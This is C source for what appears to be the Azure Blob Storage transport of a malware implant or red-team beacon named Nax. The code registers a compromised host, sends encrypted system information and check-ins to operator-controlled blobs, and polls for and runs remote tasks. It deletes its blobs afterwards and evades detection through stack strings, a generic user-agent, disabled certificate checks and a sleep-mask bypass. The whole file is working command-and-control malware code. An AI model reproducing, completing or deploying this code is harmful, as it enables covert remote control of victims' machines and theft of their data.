/* src_beacon/src/Transport/Blob.c
 * Azure Blob Storage dead-drop transport.
 *
 * Protocol:
 *   Beacon uploads   c_{sid}_{nonce}.dat   (command/checkin blob)
 *   Listener polls, processes, uploads r_{sid}_{nonce}.dat
 *   Beacon polls for r_{sid}_{nonce}.dat, downloads, deletes both blobs
 *
 * Uses WinHTTP for Azure Blob REST API (version 2020-10-02).
 * All strings are PIC-safe char arrays — no .rdata references. */

#include "Nax.h"
#include "Config.h"
#include "Transport.h"

#if NAX_TRANSPORT_PROFILE == NAX_TRANSPORT_BLOB

/* ========= [ constants ] ========= */

#define BLOB_URL_CAP      1024
#define BLOB_RESP_CAP     ( 8 * 1024 * 1024 )

/* ========= [ helpers ] ========= */

static FUNC UINT32 BlobStrLen( const CHAR* s ) {
    UINT32 n = 0;
    while ( s[n] ) n++;
    return n;
}

static FUNC UINT32 BlobStrLenW( const WCHAR* s ) {
    UINT32 n = 0;
    while ( s[n] ) n++;
    return n;
}

static FUNC VOID BlobCopyA( CHAR* dst, const CHAR* src, UINT32 len ) {
    for ( UINT32 i = 0; i < len; i++ ) dst[i] = src[i];
}

static FUNC VOID BlobCopyW( WCHAR* dst, const WCHAR* src, UINT32 len ) {
    for ( UINT32 i = 0; i < len; i++ ) dst[i] = src[i];
}

/* Convert narrow ASCII to wide, in-place copy */
static FUNC VOID BlobAsciiToWide( const CHAR* src, WCHAR* dst, UINT32 cap ) {
    UINT32 i = 0;
    while ( src[i] && i < cap - 1 ) {
        dst[i] = (WCHAR)src[i];
        i++;
    }
    dst[i] = L'\0';
}

/* Write hex nonce from 4 random bytes → 8 hex chars */
static FUNC VOID BlobHex32( PNAX_INSTANCE Nax, CHAR* out ) {
    BYTE rnd[4];
    Nax->Bcrypt.BCryptGenRandom( NULL, rnd, 4, BCRYPT_USE_SYSTEM_PREFERRED_RNG );
    CHAR hex[] = { '0','1','2','3','4','5','6','7','8','9','a','b','c','d','e','f' };
    for ( int i = 0; i < 4; i++ ) {
        out[ i * 2 ]     = hex[ ( rnd[i] >> 4 ) & 0x0F ];
        out[ i * 2 + 1 ] = hex[ rnd[i] & 0x0F ];
    }
    out[8] = '\0';
}

/* Build blob name: c_{sid}_{nonce}.dat or r_{sid}_{nonce}.dat */
static FUNC UINT32 BlobBuildName( PNAX_INSTANCE Nax, CHAR prefix, const CHAR* nonce, CHAR* out, UINT32 cap ) {
    UINT32 w = 0;
    if ( w < cap ) out[w++] = prefix;
    if ( w < cap ) out[w++] = '_';
    UINT32 sid_len = BlobStrLen( Nax->SessionId );
    for ( UINT32 i = 0; i < sid_len && w < cap - 1; i++ ) out[w++] = Nax->SessionId[i];
    if ( w < cap ) out[w++] = '_';
    UINT32 nonce_len = BlobStrLen( nonce );
    for ( UINT32 i = 0; i < nonce_len && w < cap - 1; i++ ) out[w++] = nonce[i];
    CHAR ext[] = { '.','d','a','t','\0' };
    for ( UINT32 i = 0; ext[i] && w < cap - 1; i++ ) out[w++] = ext[i];
    out[w] = '\0';
    return w;
}

/* Build full URL: {base_url}/{blob_name}{sas_token} */
static FUNC UINT32 BlobBuildUrl( PNAX_INSTANCE Nax, const CHAR* blob_name, CHAR* out, UINT32 cap ) {
    UINT32 w = 0;
    UINT32 base_len = BlobStrLen( Nax->Config.BlobBaseUrl );
    for ( UINT32 i = 0; i < base_len && w < cap - 1; i++ ) out[w++] = Nax->Config.BlobBaseUrl[i];
    if ( w < cap ) out[w++] = '/';
    UINT32 name_len = BlobStrLen( blob_name );
    for ( UINT32 i = 0; i < name_len && w < cap - 1; i++ ) out[w++] = blob_name[i];
    UINT32 sas_len = BlobStrLen( Nax->Config.BlobSasToken );
    if ( sas_len > 0 && w < cap - 1 ) out[w++] = '?';
    for ( UINT32 i = 0; i < sas_len && w < cap - 1; i++ ) out[w++] = Nax->Config.BlobSasToken[i];
    out[w] = '\0';
    return w;
}

/* ========= [ WinHTTP session management ] ========= */

static FUNC BOOL BlobEnsureSession( PNAX_INSTANCE Nax, WCHAR* host, INTERNET_PORT port ) {
    if ( Nax->hSession && Nax->hConnect ) return TRUE;

    if ( Nax->hConnect ) { Nax->Winhttp.WinHttpCloseHandle( Nax->hConnect ); Nax->hConnect = NULL; }
    if ( Nax->hSession ) { Nax->Winhttp.WinHttpCloseHandle( Nax->hSession ); Nax->hSession = NULL; }

    WCHAR ua[] = { 'M','o','z','i','l','l','a','/','5','.','0','\0' };
    Nax->hSession = Nax->Winhttp.WinHttpOpen( ua, WINHTTP_ACCESS_TYPE_AUTOMATIC_PROXY, WINHTTP_NO_PROXY_NAME, WINHTTP_NO_PROXY_BYPASS, 0 );
    if ( ! Nax->hSession ) return FALSE;

    Nax->hConnect = Nax->Winhttp.WinHttpConnect( Nax->hSession, host, port, 0 );
    if ( ! Nax->hConnect ) {
        Nax->Winhttp.WinHttpCloseHandle( Nax->hSession );
        Nax->hSession = NULL;
        return FALSE;
    }
    return TRUE;
}

static FUNC VOID BlobCloseSession( PNAX_INSTANCE Nax ) {
    if ( Nax->hConnect ) { Nax->Winhttp.WinHttpCloseHandle( Nax->hConnect ); Nax->hConnect = NULL; }
    if ( Nax->hSession ) { Nax->Winhttp.WinHttpCloseHandle( Nax->hSession ); Nax->hSession = NULL; }
}

static FUNC VOID BlobDisableSsl( PNAX_INSTANCE Nax, HINTERNET hReq ) {
    DWORD flags = SECURITY_FLAG_IGNORE_UNKNOWN_CA |
                  SECURITY_FLAG_IGNORE_CERT_DATE_INVALID |
                  SECURITY_FLAG_IGNORE_CERT_CN_INVALID |
                  SECURITY_FLAG_IGNORE_CERT_WRONG_USAGE;
    Nax->Winhttp.WinHttpSetOption( hReq, WINHTTP_OPTION_SECURITY_FLAGS, &flags, sizeof( flags ) );
}

/* ========= [ Azure Blob REST operations ] ========= */

/* PUT Blob — upload data to Azure Blob Storage
 * Azure REST: PUT https://<account>.blob.core.windows.net/<container>/<blob>?<sas>
 * Headers: x-ms-blob-type: BlockBlob, x-ms-version: 2020-10-02 */
static FUNC INT BlobPut( PNAX_INSTANCE Nax, const CHAR* url_a, const PBYTE data, UINT32 data_len ) {
    WCHAR url_w[BLOB_URL_CAP];
    BlobAsciiToWide( url_a, url_w, BLOB_URL_CAP );

    URL_COMPONENTS uc;
    MmZero( &uc, sizeof( uc ) );
    uc.dwStructSize = sizeof( uc );
    WCHAR host[256] = { 0 };
    WCHAR path[512] = { 0 };
    uc.lpszHostName     = host;
    uc.dwHostNameLength = 256;
    uc.lpszUrlPath      = path;
    uc.dwUrlPathLength  = 512;
    if ( ! Nax->Winhttp.WinHttpCrackUrl( url_w, 0, 0, &uc ) ) return NAX_ERR_NET;

    if ( ! BlobEnsureSession( Nax, host, uc.nPort ) ) return NAX_ERR_NET;

    DWORD flags = WINHTTP_FLAG_REFRESH;
    if ( uc.nScheme == INTERNET_SCHEME_HTTPS ) flags |= WINHTTP_FLAG_SECURE;

    WCHAR method[] = { 'P','U','T','\0' };
    WCHAR accept[] = { '*','/','*','\0' };
    LPCWSTR accept_types[] = { accept, NULL };
    HINTERNET hReq = Nax->Winhttp.WinHttpOpenRequest( Nax->hConnect, method, path, NULL, WINHTTP_NO_REFERER, accept_types, flags );
    if ( ! hReq ) { BlobCloseSession( Nax ); return NAX_ERR_NET; }

    if ( flags & WINHTTP_FLAG_SECURE ) BlobDisableSsl( Nax, hReq );

    /* Azure headers: x-ms-blob-type + x-ms-version */
    WCHAR hdrs[] = {
        'x','-','m','s','-','b','l','o','b','-','t','y','p','e',':',' ',
        'B','l','o','c','k','B','l','o','b','\r','\n',
        'x','-','m','s','-','v','e','r','s','i','o','n',':',' ',
        '2','0','2','0','-','1','0','-','0','2','\r','\n',
        'C','o','n','t','e','n','t','-','T','y','p','e',':',' ',
        'a','p','p','l','i','c','a','t','i','o','n','/','o','c','t','e','t','-','s','t','r','e','a','m','\r','\n',
        '\0'
    };

    INT rc = NAX_ERR_NET;
    if ( ! Nax->Winhttp.WinHttpSendRequest( hReq, hdrs, (DWORD)( -1L ), (PVOID)data, data_len, data_len, 0 ) ) goto done;
    if ( ! Nax->Winhttp.WinHttpReceiveResponse( hReq, NULL ) ) goto done;

    /* Check HTTP status: 201 Created = success */
    {
        DWORD status = 0, sz = sizeof( status );
        Nax->Winhttp.WinHttpQueryHeaders( hReq, WINHTTP_QUERY_STATUS_CODE | WINHTTP_QUERY_FLAG_NUMBER, WINHTTP_HEADER_NAME_BY_INDEX, &status, &sz, WINHTTP_NO_HEADER_INDEX );
        if ( status == 201 ) rc = NAX_OK;
        NaxDbg( Nax, "[blob] PUT status=%lu", status );
    }

done:
    Nax->Winhttp.WinHttpCloseHandle( hReq );
    return rc;
}

/* GET Blob — download blob content. Caller provides buffer.
 * Returns NAX_OK + sets *out_len. Returns NAX_ERR_NET if 404 or failure. */
static FUNC INT BlobGet( PNAX_INSTANCE Nax, const CHAR* url_a, PBYTE out, UINT32* out_len ) {
    WCHAR url_w[BLOB_URL_CAP];
    BlobAsciiToWide( url_a, url_w, BLOB_URL_CAP );

    URL_COMPONENTS uc;
    MmZero( &uc, sizeof( uc ) );
    uc.dwStructSize = sizeof( uc );
    WCHAR host[256] = { 0 };
    WCHAR path[512] = { 0 };
    uc.lpszHostName     = host;
    uc.dwHostNameLength = 256;
    uc.lpszUrlPath      = path;
    uc.dwUrlPathLength  = 512;
    if ( ! Nax->Winhttp.WinHttpCrackUrl( url_w, 0, 0, &uc ) ) return NAX_ERR_NET;

    if ( ! BlobEnsureSession( Nax, host, uc.nPort ) ) return NAX_ERR_NET;

    DWORD flags = WINHTTP_FLAG_REFRESH;
    if ( uc.nScheme == INTERNET_SCHEME_HTTPS ) flags |= WINHTTP_FLAG_SECURE;

    WCHAR method[] = { 'G','E','T','\0' };
    WCHAR accept[] = { '*','/','*','\0' };
    LPCWSTR accept_types[] = { accept, NULL };
    HINTERNET hReq = Nax->Winhttp.WinHttpOpenRequest( Nax->hConnect, method, path, NULL, WINHTTP_NO_REFERER, accept_types, flags );
    if ( ! hReq ) { BlobCloseSession( Nax ); return NAX_ERR_NET; }

    if ( flags & WINHTTP_FLAG_SECURE ) BlobDisableSsl( Nax, hReq );

    WCHAR hdrs[] = {
        'x','-','m','s','-','v','e','r','s','i','o','n',':',' ',
        '2','0','2','0','-','1','0','-','0','2','\r','\n',
        '\0'
    };

    INT rc = NAX_ERR_NET;
    if ( ! Nax->Winhttp.WinHttpSendRequest( hReq, hdrs, (DWORD)( -1L ), WINHTTP_NO_REQUEST_DATA, 0, 0, 0 ) ) goto done;
    if ( ! Nax->Winhttp.WinHttpReceiveResponse( hReq, NULL ) ) goto done;

    {
        DWORD status = 0, sz = sizeof( status );
        Nax->Winhttp.WinHttpQueryHeaders( hReq, WINHTTP_QUERY_STATUS_CODE | WINHTTP_QUERY_FLAG_NUMBER, WINHTTP_HEADER_NAME_BY_INDEX, &status, &sz, WINHTTP_NO_HEADER_INDEX );
        if ( status != 200 ) {
            NaxDbg( Nax, "[blob] GET status=%lu (not 200)", status );
            goto done;
        }
    }

    /* Read response body */
    {
        UINT32 total = 0;
        UINT32 cap   = *out_len;
        DWORD  avail = 0;
        do {
            avail = 0;
            if ( ! Nax->Winhttp.WinHttpQueryDataAvailable( hReq, &avail ) ) break;
            if ( avail == 0 ) break;
            DWORD remain = (DWORD)( cap - total );
            DWORD want   = remain < avail ? remain : avail;
            DWORD got    = 0;
            if ( ! Nax->Winhttp.WinHttpReadData( hReq, out + total, want, &got ) ) break;
            total += got;
        } while ( avail > 0 && total < cap );
        *out_len = total;
        if ( total > 0 ) rc = NAX_OK;
    }

done:
    Nax->Winhttp.WinHttpCloseHandle( hReq );
    return rc;
}

/* DELETE Blob — remove blob after processing.
 * Best-effort: failure is logged but not fatal. */
static FUNC VOID BlobDelete( PNAX_INSTANCE Nax, const CHAR* url_a ) {
    WCHAR url_w[BLOB_URL_CAP];
    BlobAsciiToWide( url_a, url_w, BLOB_URL_CAP );

    URL_COMPONENTS uc;
    MmZero( &uc, sizeof( uc ) );
    uc.dwStructSize = sizeof( uc );
    WCHAR host[256] = { 0 };
    WCHAR path[512] = { 0 };
    uc.lpszHostName     = host;
    uc.dwHostNameLength = 256;
    uc.lpszUrlPath      = path;
    uc.dwUrlPathLength  = 512;
    if ( ! Nax->Winhttp.WinHttpCrackUrl( url_w, 0, 0, &uc ) ) return;

    if ( ! BlobEnsureSession( Nax, host, uc.nPort ) ) return;

    DWORD flags = WINHTTP_FLAG_REFRESH;
    if ( uc.nScheme == INTERNET_SCHEME_HTTPS ) flags |= WINHTTP_FLAG_SECURE;

    WCHAR method[] = { 'D','E','L','E','T','E','\0' };
    WCHAR accept[] = { '*','/','*','\0' };
    LPCWSTR accept_types[] = { accept, NULL };
    HINTERNET hReq = Nax->Winhttp.WinHttpOpenRequest( Nax->hConnect, method, path, NULL, WINHTTP_NO_REFERER, accept_types, flags );
    if ( ! hReq ) return;

    if ( flags & WINHTTP_FLAG_SECURE ) BlobDisableSsl( Nax, hReq );

    WCHAR hdrs[] = {
        'x','-','m','s','-','v','e','r','s','i','o','n',':',' ',
        '2','0','2','0','-','1','0','-','0','2','\r','\n',
        '\0'
    };

    if ( Nax->Winhttp.WinHttpSendRequest( hReq, hdrs, (DWORD)( -1L ), WINHTTP_NO_REQUEST_DATA, 0, 0, 0 ) ) {
        Nax->Winhttp.WinHttpReceiveResponse( hReq, NULL );
        DWORD status = 0, sz = sizeof( status );
        Nax->Winhttp.WinHttpQueryHeaders( hReq, WINHTTP_QUERY_STATUS_CODE | WINHTTP_QUERY_FLAG_NUMBER, WINHTTP_HEADER_NAME_BY_INDEX, &status, &sz, WINHTTP_NO_HEADER_INDEX );
        NaxDbg( Nax, "[blob] DELETE status=%lu", status );
    }

    Nax->Winhttp.WinHttpCloseHandle( hReq );
}

/* ========= [ BlobProfile decoder — SAS refresh ] ========= */

/* Wire format: sas_token_len(4LE) | sas_token(var) | poll_attempts(4LE) | poll_interval_ms(4LE) */
static FUNC VOID BlobApplyProfile( PNAX_INSTANCE Nax, const PBYTE data, UINT32 data_len ) {
    if ( data_len < 12 ) return;

    UINT32 sas_len = *(UINT32*)data;
    if ( 4 + sas_len + 8 > data_len ) return;

    if ( sas_len > 0 && sas_len < sizeof( Nax->Config.BlobSasToken ) ) {
        volatile CHAR *dst = (volatile CHAR *)Nax->Config.BlobSasToken;
        const PBYTE src = data + 4;
        for ( UINT32 i = 0; i < sas_len; i++ ) dst[i] = (CHAR)src[i];
        dst[sas_len] = '\0';
        NaxDbg( Nax, "[blob] SAS refreshed (%u chars)", sas_len );
        BlobCloseSession( Nax );
    }

    UINT32 off = 4 + sas_len;
    UINT32 new_attempts  = *(UINT32*)( data + off );
    UINT32 new_interval  = *(UINT32*)( data + off + 4 );
    if ( new_attempts > 0 ) Nax->Config.BlobPollAttempts   = new_attempts;
    if ( new_interval > 0 ) Nax->Config.BlobPollIntervalMs = new_interval;
}

/* ========= [ NaxBlobPost — upload + poll + download cycle ] ========= */

FUNC INT NaxBlobPost( PNAX_INSTANCE Nax, const PWCHAR url_w, const PCHAR sid, const PBYTE body, UINT32 body_len, PBYTE resp_buf, UINT32* resp_len ) {
    (void)url_w; (void)sid;

    CHAR nonce[9];
    BlobHex32( Nax, nonce );

    /* Build c_{sid}_{nonce}.dat URL and upload */
    CHAR cmd_name[64];
    BlobBuildName( Nax, 'c', nonce, cmd_name, 64 );

    CHAR cmd_url[BLOB_URL_CAP];
    BlobBuildUrl( Nax, cmd_name, cmd_url, BLOB_URL_CAP );

    NaxDbg( Nax, "[blob] PUT %s (%u bytes)", cmd_name, body_len );
    INT rc = BlobPut( Nax, cmd_url, body, body_len );
    if ( rc != NAX_OK ) {
        NaxDbg( Nax, "[blob] PUT failed" );
        *resp_len = 0;
        return NAX_ERR_NET;
    }

    /* Build r_{sid}_{nonce}.dat URL and poll */
    CHAR resp_name[64];
    BlobBuildName( Nax, 'r', nonce, resp_name, 64 );

    CHAR resp_url[BLOB_URL_CAP];
    BlobBuildUrl( Nax, resp_name, resp_url, BLOB_URL_CAP );

    NaxDbg( Nax, "[blob] polling for %s", resp_name );

    UINT32 attempts = Nax->Config.BlobPollAttempts;
    UINT32 interval = Nax->Config.BlobPollIntervalMs;

    /* Un-gated Sleep for polling — skip sleepmask on short operational waits */
    __typeof__( Nax->Kernel32.Sleep ) pollSleep = (__typeof__( Nax->Kernel32.Sleep ))( Nax->GateOriginals.Sleep ? Nax->GateOriginals.Sleep : (PVOID)Nax->Kernel32.Sleep );

    for ( UINT32 i = 0; i < attempts; i++ ) {
        pollSleep( interval );

        UINT32 got = *resp_len;
        rc = BlobGet( Nax, resp_url, resp_buf, &got );
        if ( rc == NAX_OK && got > 0 ) {
            *resp_len = got;
            NaxDbg( Nax, "[blob] got response %s (%u bytes) after %u polls", resp_name, got, i + 1 );

            /* Cleanup: delete both command and response blobs */
            BlobDelete( Nax, cmd_url );
            BlobDelete( Nax, resp_url );
            return NAX_OK;
        }
    }

    NaxDbg( Nax, "[blob] poll timeout after %u attempts", attempts );
    /* Delete our command blob even if no response came */
    BlobDelete( Nax, cmd_url );
    *resp_len = 0;
    return NAX_ERR_NET;
}

/* ========= [ NaxBlobMain — register + heartbeat loop ] ========= */

FUNC VOID NaxBlobMain( PNAX_INSTANCE Nax ) {
    UINT32 IO_CAP     = NAX_IO_CAP;
    UINT32 RESULT_CAP = NAX_IO_CAP;
    UINT32 FRAME_CAP  = RESULT_CAP + 256;

    PBYTE resp_h   = (PBYTE)Nax->Ntdll.RtlAllocateHeap( Nax->Heap, 0, IO_CAP );
    PBYTE plain_h  = (PBYTE)Nax->Ntdll.RtlAllocateHeap( Nax->Heap, 0, IO_CAP );
    PBYTE result_h = (PBYTE)Nax->Ntdll.RtlAllocateHeap( Nax->Heap, 0, RESULT_CAP );
    PBYTE frame_h  = (PBYTE)Nax->Ntdll.RtlAllocateHeap( Nax->Heap, 0, FRAME_CAP );
    PBYTE env_h    = (PBYTE)Nax->Ntdll.RtlAllocateHeap( Nax->Heap, 0, FRAME_CAP );
    if ( !resp_h || !plain_h || !result_h || !frame_h || !env_h ) return;

    /* session id */
    BYTE raw[8];
    Nax->Bcrypt.BCryptGenRandom( NULL, raw, 8, BCRYPT_USE_SYSTEM_PREFERRED_RNG );
    NaxHexEncode( raw, 8, Nax->SessionId );
    NaxDbg( Nax, "[blob] session: %s", Nax->SessionId );
    NaxDbg( Nax, "[blob] base_url: %s", Nax->Config.BlobBaseUrl );
    NaxDbg( Nax, "[blob] poll: %ums x %u attempts", Nax->Config.BlobPollIntervalMs, Nax->Config.BlobPollAttempts );

    /* gather system info */
    NAX_SYSINFO info;
    NaxGatherSysInfo( Nax, &info );

    UINT32 frame_len = FRAME_CAP;
    UINT32 env_len   = FRAME_CAP;
    UINT32 resp_len  = IO_CAP;

    /* ---- REGISTER retry loop ---- */
    for ( ;; ) {
        frame_len = FRAME_CAP; env_len = FRAME_CAP; resp_len = IO_CAP;

        BYTE   reg_body[NAX_REG_BODY_BUF]; UINT32 reg_body_len = NAX_REG_BODY_BUF;
        if ( NaxBuildRegBody( Nax, &info, reg_body, &reg_body_len ) != NAX_OK ) continue;

        if ( NaxFrameEncode( NAX_WIRE_REGISTER, reg_body, reg_body_len, frame_h, &frame_len ) != NAX_OK ) continue;
        if ( NaxEncrypt( Nax, frame_h, frame_len, env_h, &env_len ) != NAX_OK ) continue;

        INT reg_rc = NaxBlobPost( Nax, NULL, Nax->SessionId, env_h, env_len, resp_h, &resp_len );
        NaxDbg( Nax, "[blob] REGISTER rc=%d resp=%u", reg_rc, resp_len );

        if ( reg_rc != NAX_OK || resp_len == 0 ) {
            Nax->Kernel32.Sleep( Nax->Config.SleepMs );
            continue;
        }

        UINT32 prof_plain_len = IO_CAP;
        if ( NaxDecrypt( Nax, resp_h, resp_len, plain_h, &prof_plain_len ) != NAX_OK || prof_plain_len < NAX_FRAME_HDR ) {
            NaxDbg( Nax, "[blob] REGISTER response invalid (decrypt failed)" );
            Nax->Kernel32.Sleep( Nax->Config.SleepMs );
            continue;
        }

        BYTE pft = 0; PBYTE pfb = NULL; UINT32 pfbl = 0;
        if ( NaxFrameDecode( plain_h, prof_plain_len, &pft, &pfb, &pfbl ) != NAX_OK ) {
            NaxDbg( Nax, "[blob] REGISTER response invalid (bad frame)" );
            Nax->Kernel32.Sleep( Nax->Config.SleepMs );
            continue;
        }

        if ( pft == NAX_WIRE_PROFILE ) {
            NaxDbg( Nax, "[blob] PROFILE frame received, body=%u bytes", pfbl );
            BlobApplyProfile( Nax, pfb, pfbl );
        }
        break;
    }
    NaxDbg( Nax, "[blob] REGISTER confirmed" );

    /* ---- heartbeat loop ---- */
    for ( ;; ) {
        frame_len = FRAME_CAP;
        if ( NaxBuildHeartbeat( frame_h, &frame_len ) != NAX_OK ) continue;

        env_len = FRAME_CAP;
        if ( NaxEncrypt( Nax, frame_h, frame_len, env_h, &env_len ) != NAX_OK ) continue;

        resp_len = IO_CAP;
        if ( NaxBlobPost( Nax, NULL, Nax->SessionId, env_h, env_len, resp_h, &resp_len ) != NAX_OK || resp_len == 0 ) {
            UINT32 eff_sleep = NaxEffectiveSleep( Nax );
            NaxDbg( Nax, "[blob] heartbeat: no response, sleeping %lu ms", eff_sleep );
            Nax->Kernel32.Sleep( eff_sleep );
            continue;
        }

        UINT32 plain_len = IO_CAP;
        if ( NaxDecrypt( Nax, resp_h, resp_len, plain_h, &plain_len ) != NAX_OK ) {
            UINT32 eff_sleep = NaxEffectiveSleep( Nax );
            NaxDbg( Nax, "[blob] decrypt failed (resp=%u), sleeping %lu ms", resp_len, eff_sleep );
            Nax->Kernel32.Sleep( eff_sleep );
            continue;
        }

        /* dispatch tasks */
        PBYTE  cursor    = plain_h;
        UINT32 remaining = plain_len;
        BOOL   hadTasks  = FALSE;

        while ( remaining >= NAX_FRAME_HDR ) {
            BYTE   ft = 0; PBYTE fb = NULL; UINT32 fbl = 0;
            if ( NaxFrameDecode( cursor, remaining, &ft, &fb, &fbl ) != NAX_OK ) break;

            UINT32 step = NAX_FRAME_HDR + fbl;
            if ( step > remaining ) break;
            cursor    += step;
            remaining -= step;

            if ( ft == NAX_WIRE_NO_TASKS ) break;
            if ( ft == NAX_WIRE_PROFILE ) {
                BlobApplyProfile( Nax, fb, fbl );
                continue;
            }
            if ( ft != NAX_WIRE_TASK ) continue;

            NAX_TASK task;
            if ( NaxDecodeTask( fb, fbl, &task ) != NAX_OK ) {
                NaxDbg( Nax, "[blob][task] decode FAILED fbl=%u", fbl );
                continue;
            }
            NaxDbg( Nax, "[blob][task] cmd=0x%02x id=0x%08x argsLen=%u", task.CmdId, task.TaskId, task.ArgsLen );
            hadTasks = TRUE;

            UINT32 r_tid  = 0;
            BYTE   r_stat = 0;
            UINT32 r_len  = RESULT_CAP;

            if ( ! NaxDispatch( Nax, &task, &r_tid, &r_stat, result_h, &r_len ) ) {
                NaxDbg( Nax, "[blob][task] cmd=0x%02x: no result (exit)", task.CmdId );
                continue;
            }

            NaxDbg( Nax, "[blob][task] cmd=0x%02x done: stat=0x%02x r_len=%u", task.CmdId, r_stat, r_len );
            BOOL sendOk = NaxSendResult( Nax, r_tid, r_stat, result_h, r_len, frame_h, FRAME_CAP, env_h, FRAME_CAP, resp_h, IO_CAP );
            NaxDbg( Nax, "[blob][task] result sent ok=%d", sendOk );
        }

        /* relay all subsystems */
        NAX_RELAY_CTX rctx;
        rctx.Resp    = resp_h;
        rctx.RespCap = IO_CAP;
        NaxRelayAll( Nax, result_h, RESULT_CAP, frame_h, FRAME_CAP, env_h, FRAME_CAP, &rctx );

        if ( hadTasks ) {
            NaxDbg( Nax, "[blob] burst: re-checking for tasks" );
            continue;
        }

        UINT32 eff_sleep = NaxEffectiveSleep( Nax );
        NaxDbg( Nax, "[blob] sleeping %lu ms", eff_sleep );
        Nax->Kernel32.Sleep( eff_sleep );
    }
}

#endif /* NAX_TRANSPORT_BLOB */
